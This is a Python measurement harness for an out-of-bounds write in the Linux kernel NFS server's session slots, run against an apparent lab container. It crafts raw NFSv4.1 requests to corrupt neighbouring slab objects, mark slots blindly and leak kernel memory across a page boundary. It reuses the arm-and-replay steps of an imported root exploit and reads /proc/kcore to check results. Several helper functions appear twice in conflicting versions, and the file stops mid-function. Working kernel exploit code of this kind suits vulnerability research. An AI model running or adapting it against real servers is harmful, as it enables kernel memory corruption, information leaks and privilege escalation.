#!/usr/bin/env python3
"""aimed_inst1.py -- empirical measurement harness for the nfsd4_slot OOB write
on lab instance inst-1 (nfsd LXC at 10.0.3.50:2049).

Instrument only: /proc/kcore is used as an oracle, never inside a chain.

Modes
  map                 42-slot session, kcore layout table (sanity)
  facts  [L,L,..]     exactly what a tag of length L writes into Succ(w)
  marker              T1: blind marker discovery + free-chunk freelist safety
  tail                T2: aim at the page-offset-0xF60 slot, leak the next page
  live                T3: live re-read proof + DRC repeat count
  rate   [n] [groom]  T4: adjacency rate over n sessions
                      groom = none | preconn:N | postconn:N | conn+gi
"""
import json
import os
import socket
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)
import nfs2root_final as F                                       # noqa: E402
import perm_inst1 as P                                           # noqa: E402
from kcore import KCore                                          # noqa: E402

SLOT = 0x60
GROUP_INFO = 0xFFFFFE0000000008
CACHETHIS, INITIALIZED, CACHED, INUSE = 0x02, 0x04, 0x08, 0x01
HOST = os.environ.get("AIM_HOST", "10.0.3.50")
PORT = int(os.environ.get("AIM_PORT", "2049"))
DATALEN = int(os.environ.get("AIM_DATALEN", "4096"), 0)
MARKSEQ = 0x00532700            # measured: seqid written into Succ(w) by any L>=24 tag
HLO, HHI = F.HLO, F.HHI
MODLO, MODHI = F.MODLO, F.MODHI
STATUS = {10001: "BADHANDLE", 10008: "NOMEM", 10018: "INVAL", 10022: "STALE",
          10025: "BAD_SESSION", 10026: "BADSLOT", 10027: "BAD_SEQID",
          10043: "TOO_MANY_OPS", 10058: "REP_TOO_BIG", 10063: "SEQ_MISORDERED",
          10067: "CONN_NOT_BOUND", 10074: "JUKEBOX", 10076: "SEQ_FALSE_RETRY",
          10085: "REP_TOO_BIG_TO_CACHE", 10090: "REQ_TOO_BIG"}
SFIELD = {0: "sl_seqid", 4: "sl_status", 8: "cr_uid", 0xc: "cr_gid",
          0x10: "cr_group_info", 0x18: "cr_flavor", 0x20: "cr_raw_principal",
          0x28: "cr_principal", 0x30: "cr_targ_princ", 0x38: "cr_gss_mech",
          0x40: "sl_datalen", 0x44: "sl_opcnt", 0x46: "sl_flags",
          0x47: "sl_data"}

_log = []


_fh = [None]


def L(msg=""):
    print(msg, flush=True)
    _log.append(msg)
    if _fh[0] is not None:
        _fh[0].write(msg + "\n")
        _fh[0].flush()


def sname(st):
    if st is None:
        return "NONE"
    if isinstance(st, str):
        return st
    return "%d/%s" % (st, STATUS.get(st, "?"))


def k32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def k64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def canon(p):
    return HLO <= p < HHI


# ------------------------------------------------------------------- RPC layer
class RPC:
    """Raw NFSv4.1-over-TCP client that never hides an error status."""

    def __init__(self, host=HOST, port=PORT):
        self.s = socket.create_connection((host, port), timeout=10)
        self.s.settimeout(30)
        self.xid = 0x30000000 + (os.getpid() & 0xfff)
        self.full = b""

    def call(self, body, flavor=F.AUTH_NULL):
        self.xid += 1
        msg = F.rpc(self.xid, body, flavor)
        self.s.sendall(struct.pack(">I", 0x80000000 | len(msg)) + msg)
        d = self.recv()
        self.full = d
        if not d or len(d) < 24:
            return None, b"", d
        if d[8:12] != b"\x00\x00\x00\x00":
            return "rpc_denied_%d" % struct.unpack(">I", d[8:12])[0], b"", d
        off = 20 + ((struct.unpack(">I", d[16:20])[0] + 3) // 4) * 4
        if off + 8 > len(d):
            return None, b"", d
        if F.u32(d, off) != 0:                    # RPC accept_stat
            return "accept_stat_%d" % F.u32(d, off), b"", d
        body = d[off + 4:]                        # compound status + tag + ops
        return F.u32(body, 0), body, d            # NFSv4 compound status

    def recv(self):
        data, last = b"", False
        while not last:
            h = self.s.recv(4)
            if len(h) < 4:
                return None
            n = struct.unpack(">I", h)[0]
            last = bool(n & 0x80000000)
            n &= 0x7FFFFFFF
            chunk = b""
            while len(chunk) < n:
                p = self.s.recv(n - len(chunk))
                if not p:
                    return None
                chunk += p
            data += chunk
        return data

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass


def exchange_id(nf):
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(b"aim-" + os.urandom(6).hex().encode())
                                 + F.p32(0) + F.p32(0) + F.p32(0)]))[1]
    st, ops = F.walk(r)
    if not ops:
        raise RuntimeError("EXCHANGE_ID %s" % sname(st))
    return struct.unpack_from(">Q", r, ops[0][2])[0]


_cs = {}


def create_sess(nf, clid, seqno, nslots, cached=F.CACHED):
    """CREATE_SESSION is itself a DRC slot: cs_seqid must be slot+1 per client."""
    seqno = _cs.get(clid, 0) + 1
    _cs[clid] = seqno
    st, r, _ = nf.call(F.compound(b"", [F.create_session(clid, seqno, cached, nslots)]))
    st2, ops = F.walk(r)
    if not ops or ops[0][1]:
        raise RuntimeError("CREATE_SESSION(%d) %s" % (nslots, sname(st2)))
    o = ops[0][2]
    return r[o:o + 16], F.u32(r, o + 36), F.u32(r, o + 44)


def seq(nf, sid, seqid, cachethis, slot, tag=b"", flavor=F.AUTH_NULL):
    return nf.call(F.compound(tag, [F.sequence(sid, seqid, cachethis, slot)]), flavor)


def prime(nf, sid, n, uid0=5000, gid0=7000, gids_n=14, cachethis=1, seqid=1,
          slots=None, flavor=F.AUTH_UNIX):
    """Prime slots with DISTINCT AUTH_UNIX uids.  tag length 0 -> sl_datalen 0
    -> no OOB copy: the prime itself is invisible to the neighbour slot."""
    ok = 0
    for i in (range(n) if slots is None else slots):
        if flavor == F.AUTH_UNIX:
            F.CRED[0] = (uid0 + i, [gid0 + gids_n * i + k for k in range(gids_n)],
                         b"p%03d" % i)
        st = seq(nf, sid, seqid, cachethis, i, flavor=flavor)[0]
        F.CRED[0] = None
        if st == 0:
            ok += 1
    return ok


def prime_one(nf, sid, i, seqid, uid0=5000, gid0=7000, gids_n=14, cachethis=1):
    return prime(nf, sid, 0, uid0, gid0, gids_n, cachethis, seqid, slots=[i])


def corrupt_tag(datalen=DATALEN):
    return F.corrupt_tag(datalen)


def tag_pat(n):
    return bytes(((0xA0 + i) & 0xFF) for i in range(n))


# ---------------------------------------------------------------- kcore oracle
def slot_by_index(kc, sess, n):
    return [P.read_slot(kc, P.slot_addr(kc, sess, i)) for i in range(n)]


def succ_map(m):
    by_addr = {s["addr"]: i for i, s in enumerate(m)}
    return {i: by_addr.get(s["addr"] + SLOT) for i, s in enumerate(m)}


def page_counts(m):
    d = {}
    for s in m:
        d[s["page"]] = d.get(s["page"], 0) + 1
    return d


def diff_slot(before, after):
    out = []
    for o in range(min(len(before), len(after))):
        if before[o] != after[o]:
            f = max([k for k in SFIELD if k <= o])
            out.append((o, before[o], after[o], SFIELD[f]))
    return out


# ------------------------------------------------------------------ conn scan
def conn_recs(raw, span=0x1000, step=0x40, start=0):
    out = []
    for o in range(start, min(span, len(raw)) - 0x40 + 1, step):
        cb = k64(raw, o + 0x28)
        if not (MODLO <= cb < MODHI):
            continue
        xp = k64(raw, o + 0x10)
        se = k64(raw, o + 0x30)
        if not (HLO <= xp < HHI and HLO <= se < HHI):
            continue
        if raw[o + 0x38] > 3:
            continue
        out.append(dict(o=o, q0=k64(raw, o), q8=k64(raw, o + 8), xp=xp,
                        nx=k64(raw, o + 0x18), pr=k64(raw, o + 0x20),
                        cb=cb, ses=se, flags=raw[o + 0x38]))
    return out


def classify_page(kc, page):
    """(a) kmalloc-64 conn page, (b) other kmalloc page, (c) zero page."""
    try:
        raw = kc.read(page, 0x1000)
    except (ValueError, OSError) as exc:
        return "ERR", [], b"", str(exc)
    recs = conn_recs(raw)
    if recs:
        return "a", recs, raw, ""
    if raw.count(0) == 0x1000:
        return "c", [], raw, ""
    return "b", [], raw, ""


def page_kind(raw):
    if raw.count(0) == 0x1000:
        return "zero"
    recs = conn_recs(raw)
    if recs:
        return "conn-page(%d)" % len(recs)
    return "other"


# =============================================================== mode: map
def mode_map(nslots=42):
    nf = RPC()
    clid = exchange_id(nf)
    sid, cached, reqs = create_sess(nf, clid, 1, nslots)
    ok = prime(nf, sid, nslots)
    kc = KCore()
    sess, _ = P.find_session(kc, sid)
    if not sess:
        L("[!] session not in kcore")
        return 3
    m = slot_by_index(kc, sess, nslots)
    L("session=%s primed=%d/%d granted maxreqs=%d sess_obj=%#x"
      % (sid.hex(), ok, nslots, reqs, sess))
    for i, s in enumerate(m):
        L("  %2d addr=%#012x off=%03x uid=%d gi=%#x fl=%d datalen=%d flags=%#04x"
          " seqid=%d" % (i, s["addr"], s["off"], s["uid"], s["gi"], s["flavor"],
                         s["datalen"], s["flags"], s["seqid"]))
    sm = succ_map(m)
    L("pages=%s" % {("%#x" % k): v for k, v in page_counts(m).items()})
    L("succ: %s" % ", ".join("%d->%s" % (i, sm[i]) for i in range(nslots)))
    return 0


# ============================================================= mode: facts
TAGS = [0, 8, 16, 20, 22, 24, 26, 32, 40, 42, 48, 56, 60, 64]


def mode_facts(*lens):
    lens = list(lens) or TAGS
    nf = RPC()
    clid = exchange_id(nf)
    sid, cached, reqs = create_sess(nf, clid, 1, 42)
    ok = prime(nf, sid, 42)
    kc = KCore()
    sess, _ = P.find_session(kc, sid)
    if not sess:
        L("[!] session not in kcore")
        return 3
    m = slot_by_index(kc, sess, 42)
    sm = succ_map(m)
    L("session=%s primed=%d/42 (empty tag => datalen 0 => no OOB) pages=%s"
      % (sid.hex(), ok,
         {("%#x" % k): v for k, v in page_counts(m).items()}))
    used = set()
    pairs = []
    for i in range(42):
        j = sm[i]
        if j is None or i in used or j in used or m[j]["page"] != m[i]["page"]:
            continue
        used.update((i, j))
        pairs.append((i, j))
    L("disjoint adjacent pairs: %s" % ", ".join("%d->%d" % p for p in pairs))
    rows = []
    for l_, (w, j) in zip(lens, pairs):
        before_n = kc.read(m[j]["addr"], SLOT)
        st = seq(nf, sid, 2, 1, w, tag_pat(l_))[0]
        aw = kc.read(m[w]["addr"], SLOT)
        an = kc.read(m[j]["addr"], SLOT)
        d = diff_slot(before_n, an)
        L("[L=%2d] w=%d Succ=%d status=%s  w.datalen=%-4d  changed=%-3d last=+%s"
          % (l_, w, j, sname(st), k32(aw, 0x40), len(d),
             ("%02x" % d[-1][0]) if d else "-"))
        if d:
            L("       %s" % " ".join("+%02x:%02x>%02x(%s)"
                                     % (o, b, a, f) for o, b, a, f in d))
        rows.append(dict(L=l_, w=w, j=j, datalen=k32(aw, 0x40), ndiff=len(d),
                         diffs=[[o, b, a, f] for o, b, a, f in d]))
    with open(os.path.join(HERE, "aimed_inst1_facts.json"), "w") as fh:
        json.dump(rows, fh, indent=1)
    return 0


# ============================================================ mode: marker
def mark_tag(uid=0xFFFFFFFE, gid=0xFFFFFFFE, gi=GROUP_INFO, taglen=21):
    """Discovery mark.  Page-safe (copy length 44+taglen <= 89, so it can never
    cross into the next physical page even for the 0xF60 slot) and
    freepointer-safe for taglen <= 32 (SLUB freepointer of kmalloc-96 is at
    +0x30).  uid/gid = 0xFFFFFFFE make same_creds() short-circuit on uid_eq()
    so nothing is ever dereferenced: a marked slot answers SEQ_FALSE_RETRY."""
    t = bytearray(taglen)
    struct.pack_into("<I", t, 1, uid)
    struct.pack_into("<I", t, 5, gid)
    struct.pack_into("<Q", t, 9, gi)
    return bytes(t)


def slot_like(raw, o):
    """Does the 0x60-byte object at raw[o:] look like a live nfsd4_slot?"""
    gi = k64(raw, o + 0x10)
    fl = raw[o + 0x46]
    return (canon(gi) and gi % 8 == 0 and (fl & ~0x1F) == 0
            and k32(raw, o + 0x40) <= 0x10000)


def fp_candidate(raw, o):
    """SLUB keeps the freepointer inside the object; with
    CONFIG_SLAB_FREELIST_HARDENED the stored qword is neither zero nor a
    canonical pointer."""
    for off in range(0, SLOT - 8, 8):
        v = k64(raw, o + off)
        if 0 < v < HLO or v >= 0xFFFFC90000000000:
            return off
    return None


def gid_entry(kc, raw, o, uid0=5000, gid0=7000, gids_n=14):
    """If the 0x60-byte object at raw[o:] is a sunrpc unix_gid cache entry it
    holds a pointer to a 14-gid group_info built from our priming uids.
    Return dict(off, gi, ngroups, uid) or None."""
    for off in range(0, SLOT - 8, 8):
        g = k64(raw, o + off)
        if not (canon(g) and g % 8 == 0):
            continue
        try:
            gh = kc.read(g, 0x40)
        except (ValueError, OSError):
            continue
        ng = struct.unpack_from("<i", gh, 4)[0]
        if not (1 <= ng <= 32) or 8 + 4 * ng > 0x40:
            continue
        gids = [struct.unpack_from("<I", gh, 8 + 4 * k)[0] for k in range(min(3, ng))]
        for i in range(64):
            if gids == [gid0 + gids_n * i + k for k in range(3)]:
                return dict(off=off, gi=g, ngroups=ng, uid=i)
    return None


def do_mark(nf, sid, w, tag, seqid=2):
    return seq(nf, sid, seqid, 1, w, tag)[0]


def do_probe(nf, sid, k, datalen=0):
    """Probe slot k with seqid == the seqid a mark writes (0x00532700).
      * marked slot   -> check_slot_seqid -> replay_cache -> replay_matches_cache
                         fails on uid_eq -> nfserr_seq_false_retry (10076).
                         store_cache_entry is skipped, so the slot's cred is
                         never released and no pointer is dereferenced.
      * clean slot    -> nfserr_seq_misordered (10063).
    """
    st, body, full = seq(nf, sid, MARKSEQ, 1, k)
    hit = (st == 10076)
    return st, hit, (body[-datalen:] if (datalen and body and len(body) >= datalen)
                     else b""), len(full)


def discover(nf, sid, order, kc=None, sess=None, nslots=42, tag=None):
    """Run the blind prime/mark/probe discovery for the writers in `order`.
    Returns (disc, stats)."""
    tag = tag or mark_tag()
    disc, hist, marks, anomalies, probes = {}, {}, {}, [], 0
    for w in order:
        st = do_mark(nf, sid, w, tag)
        marks[sname(st)] = marks.get(sname(st), 0) + 1
        hits = []
        for k in range(nslots):
            st2, hit, _, _ = do_probe(nf, sid, k)
            probes += 1
            hist[sname(st2)] = hist.get(sname(st2), 0) + 1
            if hit:
                hits.append(k)
        known = set(v for v in disc.values() if v is not None)
        fresh = [k for k in hits if k not in known]
        disc[w] = fresh[0] if len(fresh) == 1 else None
        if len(fresh) != 1:
            anomalies.append((w, sname(st), hits, sorted(known)))
    return disc, dict(marks=marks, hist=hist, probes=probes, anomalies=anomalies)


def mode_marker(nfill=0, nslots=42):
    """T1: marker discovery, measured blind, then compared with kcore.

    prime(i)   SEQ(i, 1, cachethis=1, tag='')   clean slot, creds stored,
                                                sl_datalen 0 => no OOB copy
    mark(w)    SEQ(w, 2, cachethis=1, tag=21)   68-byte OOB copy into Succ(w):
                                                sl_seqid := 0x00532700,
                                                uid/gid := 0xFFFFFFFE,
                                                gi := GROUP_INFO  (bytes
                                                0x00..0x2B only: page-safe and
                                                freepointer-safe)
    probe(k)   SEQ(k, 0x00532700, cachethis=1)  10076 SEQ_FALSE_RETRY iff k is
                                                marked, 10063 otherwise
    """
    nf = RPC()
    clid = exchange_id(nf)
    kc = KCore()
    out = {}
    for passname in ("index-order", "memory-order(desc = leak order)"):
        sid, cached, reqs = create_sess(nf, clid, 1, nslots)
        okp = prime(nf, sid, nslots)
        sess, _ = P.find_session(kc, sid)
        if not sess:
            L("[!] session not in kcore")
            return 3
        m = slot_by_index(kc, sess, nslots)
        truth = succ_map(m)
        L("")
        L("[T1/%s] victim=%s primed=%d/%d maxreqs=%d pages=%s"
          % (passname, sid.hex(), okp, nslots, reqs,
             {("%#x" % k): v for k, v in page_counts(m).items()}))
        if passname == "index-order":
            order = list(range(nslots))
        else:
            order = [i for i in sorted(range(nslots), key=lambda i: -m[i]["addr"])]
        t0 = time.time()
        disc, st = discover(nf, sid, order, nslots=nslots)
        L("[T1/%s] %d marks + %d probes in %.1fs ; mark-call statuses %s"
          % (passname, len(order), st["probes"], time.time() - t0, st["marks"]))
        L("[T1/%s] probe status histogram: %s"
          % (passname, ", ".join("%s x%d" % (k, v)
                                 for k, v in sorted(st["hist"].items()))))
        if st["anomalies"]:
            L("[T1/%s] writers whose mark could not be attributed (mark status,"
              " marked-set, already-known set): %s"
              % (passname, st["anomalies"][:6]))
        agree = sum(1 for w in range(nslots)
                    if disc.get(w) is not None and disc.get(w) == truth[w])
        got = sum(1 for w in range(nslots) if disc.get(w) is not None)
        L("[T1/%s] discovered %d/%d writers, of which correct %d ; blind =="
          " kcore: %d/%d" % (passname, got, nslots, agree, agree, nslots))
        # page structure + permutation property
        by_page = {}
        for i, s in enumerate(m):
            by_page.setdefault(s["page"], []).append((s["off"], i))
        for page, lst in sorted(by_page.items()):
            lst.sort()
            succ_in = [(i, truth[i]) for _, i in lst
                       if truth[i] is not None and m[truth[i]]["page"] == page]
            inside = set(i for i, _ in succ_in)
            img = sorted(m[truth[i]]["off"] for i, _ in succ_in)
            dom = sorted(m[i]["off"] for i, _ in succ_in)
            L("[T1/%s] page %#x: %d slots %s"
              % (passname, page, len(lst),
                 ",".join("%03x" % o for o, _ in lst)))
            L("[T1/%s]   Succ inside page %d/%d ; Succ.off==w.off+0x60 for all:"
              " %s ; leaves page: %s"
              % (passname, len(succ_in), len(lst),
                 all(m[truth[i]]["off"] == (m[i]["off"] + SLOT) & 0xFFF
                     for i, _ in succ_in),
                 [(i, hex(m[i]["off"])) for _, i in lst if i not in inside]))
            L("[T1/%s]   image(Succ offsets) == domain - {0xF60}: %s"
              % (passname, img == [o for o in dom if o != 0xF60]))
        m2 = slot_by_index(kc, sess, nslots)
        marked = [i for i in range(nslots) if m2[i]["seqid"] == MARKSEQ]
        L("[T1/%s] %d/%d slots carry sl_seqid=0x00532700 after the run; slot"
          " states of 6 of them: %s"
          % (passname, len(marked), nslots,
             ", ".join("%d(uid=%d gi=%#x dl=%d fl=%#x)"
                       % (i, m2[i]["uid"], m2[i]["gi"], m2[i]["datalen"],
                          m2[i]["flags"]) for i in marked[:6])))
        out[passname] = dict(sid=sid.hex(), disc=disc, truth=truth,
                             marks=st["marks"], hist=st["hist"],
                             probes=st["probes"], agree=agree, got=got,
                             marked=marked)
    with open(os.path.join(HERE, "aimed_inst1_marker.json"), "w") as fh:
        json.dump(out, fh, indent=1)
    return 0


# ========================================================= mode: freechunk
def mode_freechunk(taglen=21, nslots=8):
    """T1b: mark Succ(w) when it is a FREE kmalloc-96 chunk, then force
    allocations and look for freelist damage.  Also measures the SLUB
    freepointer offset for kmalloc-96."""
    nf = RPC()
    clid = exchange_id(nf)
    sid, cached, reqs = create_sess(nf, clid, 1, nslots)
    prime(nf, sid, nslots)
    kc = KCore()
    sess, _ = P.find_session(kc, sid)
    if not sess:
        L("[!] session not in kcore")
        return 3
    m = slot_by_index(kc, sess, nslots)
    page = m[0]["page"]
    raw = kc.read(page, 0x1000)
    mine = set(s["addr"] for s in m)
    counts = {}
    for o in range(0, 0x1000 - SLOT + 1, SLOT):
        if page + o in mine:
            continue
        for off in range(0, SLOT - 8, 8):
            v = k64(raw, o + off)
            if 0 < v < HLO or v >= 0xFFFFC90000000000:
                counts[off] = counts.get(off, 0) + 1
    fpo = max(counts, key=counts.get) if counts else 0x30
    L("[free] page %#x: %d of %d objects are slots of this %d-slot session"
      % (page, len(m), 0x1000 // SLOT, nslots))
    L("[free] nonzero non-canonical qword per 8-byte offset over the %d non-slot"
      " objects: %s" % (0x1000 // SLOT - len(m),
                        ", ".join("%#04x:%d" % (k, v) for k, v in sorted(counts.items()))))
    L("[free] => SLUB freepointer offset for kmalloc-96 = +%#04x" % fpo)
    by_addr = {s["addr"]: i for i, s in enumerate(m)}
    cand = [i for i in range(nslots)
            if m[i]["addr"] + SLOT not in by_addr
            and fp_candidate(raw, (m[i]["addr"] + SLOT) & 0xFFF) is not None]
    L("[free] writers whose Succ looks like a FREE chunk: %s" % cand)
    if not cand:
        L("[!] no free-chunk Succ in this session")
        return 4
    rows = []
    for w in cand:
        a = m[w]["addr"] + SLOT
        before = kc.read(a, SLOT)
        st = do_mark(nf, sid, w, mark_tag(taglen=taglen))
        after = kc.read(a, SLOT)
        d = diff_slot(before, after)
        fp_ok = before[fpo:fpo + 8] == after[fpo:fpo + 8]
        rows.append(dict(w=w, addr=a, taglen=taglen, ndiff=len(d),
                         last=(d[-1][0] if d else None), fp_off=fpo, fp_ok=fp_ok,
                         before=before[0x28:0x38].hex(), after=after[0x28:0x38].hex()))
        L("[free] w=%d Succ=%#x status=%s taglen=%d copy=%d changed=%d (last +%s)"
          " freepointer@+%#x intact=%s [%s]->[%s]"
          % (w, a, sname(st), taglen, 44 + taglen, len(d),
             ("%02x" % d[-1][0]) if d else "-", fpo, fp_ok,
             before[0x28:0x38].hex(), after[0x28:0x38].hex()))
    t0 = time.time()
    made = 0
    try:
        for i in range(4):
            s, _, _ = create_sess(nf, clid, 20 + i, 42)
            prime(nf, s, 42, uid0=6000, gid0=9000, flavor=F.AUTH_NULL)
            made += 1
    except (OSError, RuntimeError) as exc:
        L("[free] ALLOCATION FAILED after %d sessions: %r" % (made, exc))
    L("[free] %d/4 x 42 kmalloc-96 allocations issued after the marks:"
      " nfsd alive=%s (%.1fs)" % (made, made == 4, time.time() - t0))
    try:
        st, hit, _, n = do_probe(nf, sid, cand[0])
        L("[free] follow-up probe on marked index %d -> %s"
          % (cand[0], sname(st)))
    except OSError as exc:
        L("[free] follow-up probe failed: %r" % exc)
    L("[free] dmesg check must be run separately (see the run wrapper)")
    with open(os.path.join(HERE, "aimed_inst1_fc_%d.json" % taglen), "w") as fh:
        json.dump(dict(taglen=taglen, rows=rows, counts=counts, fpo=fpo), fh,
                  indent=1)
    return 0



# ------------------------------------------------- F.nfs client leak helpers
def f_exchange(nf):
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(b"aim-" + os.urandom(6).hex().encode())
                                 + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    return struct.unpack_from(">Q", r, ops[0][2])[0]


def f_session(nf, clid, nslots=42, cached=F.CACHED):
    cs = F._cs if hasattr(F, "_cs") else {}
    n = cs.get(clid, 0) + 1
    cs[clid] = n
    F._cs = cs
    r = nf.call(F.compound(b"", [F.create_session(clid, n, cached, nslots)]))
    st, ops = F.walk(r)
    if not ops or ops[0][1]:
        raise RuntimeError("CREATE_SESSION %s" % sname(st))
    o = ops[0][2]
    return r[o:o + 16]


def f_prime(nf, sid, n, uid0=5000, gid0=7000, gids_n=14):
    ok = 0
    for i in range(n):
        F.CRED[0] = (uid0 + i, [gid0 + gids_n * i + k for k in range(gids_n)],
                     b"p%03d" % i)
        r = nf.call(F.compound(b"", [F.sequence(sid, 1, 1, i)]), F.AUTH_UNIX)
        if F.walk(r)[0] == 0:
            ok += 1
    F.CRED[0] = None
    return ok


def f_replay(nf, sid, seqid, slot, datalen=DATALEN):
    r = nf.call(F.compound(b"", [F.sequence(sid, seqid, 1, slot)]))
    if r and len(r) >= datalen:
        return r[-datalen:]
    return None


# ============================================================== mode: tail
def replay_leak(nf, sid, t, cands, datalen=DATALEN):
    """Replay slot t with each candidate seqid until a full-size blob comes
    back.  Succ(w).sl_seqid == (compound_status_of_the_writing_request << 8),
    so the candidate set is {kcore value, 0x00532700 (status 10067), 0}."""
    tried = []
    for sq in cands:
        st, body, full = seq(nf, sid, sq, 1, t)
        blob = body[-datalen:] if body and len(body) >= datalen else b""
        tried.append((sq, sname(st), len(blob)))
        if blob:
            return sq, st, blob, full, tried
    return None, st, b"", b"", tried


def arm_and_leak(nf, sid, w, t, datalen=DATALEN, kc=None, taddr=None,
                 arm_seqid=2):
    """Arm target slot t through writer w exactly the way the exploit does
    (nfs2root_final.leak_once): write corrupt_tag(DATALEN) on w, then write a
    42-byte short_tag on w - the second write re-stores the cred and leaves
    sl_datalen at DATALEN, and its compound status (10067) becomes the target's
    sl_seqid (0x00532700) - then replay t with that seqid."""
    L("[arm] step1 SEQ(w=%d,seqid=%d,cachethis=1,tag=64=corrupt_tag(%d))"
      % (w, arm_seqid, datalen))
    st_arm = seq(nf, sid, arm_seqid, 1, w, corrupt_tag(datalen))[0]
    L("[arm] step1 -> %s" % sname(st_arm))
    if kc is not None and taddr is not None:
        a = P.read_slot(kc, taddr)
        L("[arm] target t=%d after step1: seqid=%#x status=%#x datalen=%d"
          " opcnt=%d flags=%#04x gi=%#x" % (t, a["seqid"], a["status"],
                                            a["datalen"], a["opcnt"],
                                            a["flags"], a["gi"]))
    L("[arm] step2 SEQ(w=%d,seqid=%d,cachethis=1,tag=42=short_tag)"
      % (w, arm_seqid + 1))
    st_pol = seq(nf, sid, arm_seqid + 1, 1, w, F.short_tag(GROUP_INFO))[0]
    L("[arm] step2 -> %s" % sname(st_pol))
    if kc is not None and taddr is not None:
        a = P.read_slot(kc, taddr)
        L("[arm] target t=%d after step2: seqid=%#x status=%#x datalen=%d"
          " opcnt=%d flags=%#04x gi=%#x" % (t, a["seqid"], a["status"],
                                            a["datalen"], a["opcnt"],
                                            a["flags"], a["gi"]))
    if kc is not None and taddr is not None:
        # exact seqid only: a candidate equal to sl_seqid+1 would take the
        # non-replay path and release the (fake, read-only) slot cred
        cands = [P.read_slot(kc, taddr)["seqid"]]
    else:
        cands = [MARKSEQ]
    seen, uniq = set(), []
    for c in cands:
        if c not in seen:
            seen.add(c)
            uniq.append(c)
    sq, st, blob, full, tried = replay_leak(nf, sid, t, uniq, datalen)
    return st_arm, st, blob, full, tried



# ------------------------------------------------- F.nfs client leak helpers
def f_exchange(nf):
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(b"aim-" + os.urandom(6).hex().encode())
                                 + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    return struct.unpack_from(">Q", r, ops[0][2])[0]


def f_session(nf, clid, nslots=42, cached=F.CACHED):
    cs = F._cs if hasattr(F, "_cs") else {}
    n = cs.get(clid, 0) + 1
    cs[clid] = n
    F._cs = cs
    r = nf.call(F.compound(b"", [F.create_session(clid, n, cached, nslots)]))
    st, ops = F.walk(r)
    if not ops or ops[0][1]:
        raise RuntimeError("CREATE_SESSION %s" % sname(st))
    o = ops[0][2]
    return r[o:o + 16]


def f_prime(nf, sid, n, uid0=5000, gid0=7000, gids_n=14):
    ok = 0
    for i in range(n):
        F.CRED[0] = (uid0 + i, [gid0 + gids_n * i + k for k in range(gids_n)],
                     b"p%03d" % i)
        r = nf.call(F.compound(b"", [F.sequence(sid, 1, 1, i)]), F.AUTH_UNIX)
        if F.walk(r)[0] == 0:
            ok += 1
    F.CRED[0] = None
    return ok


def f_replay(nf, sid, seqid, slot, datalen=DATALEN):
    r = nf.call(F.compound(b"", [F.sequence(sid, seqid, 1, slot)]))
    if r and len(r) >= datalen:
        return r[-datalen:]
    return None


# ============================================================== mode: tail
def replay_leak(nf, sid, t, cands, datalen=DATALEN):
    """Replay slot t with each candidate seqid until a full-size blob comes
    back.  Succ(w).sl_seqid == (compound_status_of_the_mark << 8), so the
    candidate set is {kcore value, 0 (mark succeeded), 0x00532700 (10067)}."""
    tried = []
    for sq in cands:
        st, body, full = seq(nf, sid, sq, 1, t)
        blob = body[-datalen:] if body and len(body) >= datalen else b""
        tried.append((sq, sname(st), len(blob)))
        if blob:
            return sq, st, blob, full, tried
    return None, st, b"", b"", tried


def arm_and_leak(nf, sid, w, t, datalen=DATALEN, kc=None, taddr=None,
                 arm_seqid=2):
    """Arm target slot t through writer w, then replay t."""
    st_arm = seq(nf, sid, arm_seqid, 1, w, corrupt_tag(datalen))[0]
    cands = []
    if kc is not None and taddr is not None:
        cands.append(P.read_slot(kc, taddr)["seqid"])
    cands += [0, MARKSEQ]
    seen, uniq = set(), []
    for c in cands:
        if c not in seen:
            seen.add(c)
            uniq.append(c)
    sq, st, blob, full, tried = replay_leak(nf, sid, t, uniq, datalen)
    return st_arm, st, blob, full, tried


def find_tail(m):
    """t = slot at page offset 0xF60 ; w = its address predecessor in-session."""
    by_addr = {s["addr"]: i for i, s in enumerate(m)}
    for i, s in enumerate(m):
        if s["off"] == 0xF60:
            return i, by_addr.get(s["addr"] - SLOT), s["addr"]
    return None, None, None


def mode_tail(nslot=42, nfill=0):
    """T2: aim at the slot sitting at page offset 0xF60 (the last object of the
    kmalloc-96 slab page) and leak across the page boundary, using the
    exploit's own two-step arm + replay (nfs2root_final.leak_once)."""
    F.DATALEN, F.NSLOTS = DATALEN, 42
    nf = F.NFS(HOST, PORT)
    clid = f_exchange(nf)
    kc = KCore()
    sid = t = w = taddr = None
    for attempt in range(8):
        sid = f_session(nf, clid, nslot)
        okp = f_prime(nf, sid, nslot)
        sess, _ = P.find_session(kc, sid)
        if not sess:
            L("[!] session not in kcore")
            return 3
        m = slot_by_index(kc, sess, nslot)
        t, w, taddr = find_tail(m)
        L("[T2] session=%s primed=%d/%d pages=%s -> t=%s w=%s"
          % (sid.hex(), okp, nslot,
             {("%#x" % k): v for k, v in page_counts(m).items()}, t, w))
        if t is not None and w is not None:
            break
    if t is None or w is None:
        L("[T2] 8 sessions without a 0xF60 slot of ours (offsets %s)"
          % ",".join("%03x" % s["off"] for s in m))
        return 4
    np_ = (taddr & ~0xFFF) + 0x1000
    nxt = 0x1000 - ((taddr + 0x47) & 0xFFF)
    L("[T2] t=%d @%#x page=%#x off=%#x ; w=%d @%#x ; window base t+0x47=%#x ;"
      " next page %#x starts at blob offset %d (%#x); the blob can carry %d"
      " bytes of it" % (t, taddr, m[t]["page"], m[t]["off"], w, m[w]["addr"],
                        taddr + 0x47, np_, nxt, nxt, DATALEN - nxt))
    L("[T2] kcore page kinds: slot page=%s ; next page=%s"
      % (page_kind(kc.read(m[t]["page"], 0x1000)), page_kind(kc.read(np_, 0x1000))))
    F.SEEN.clear()
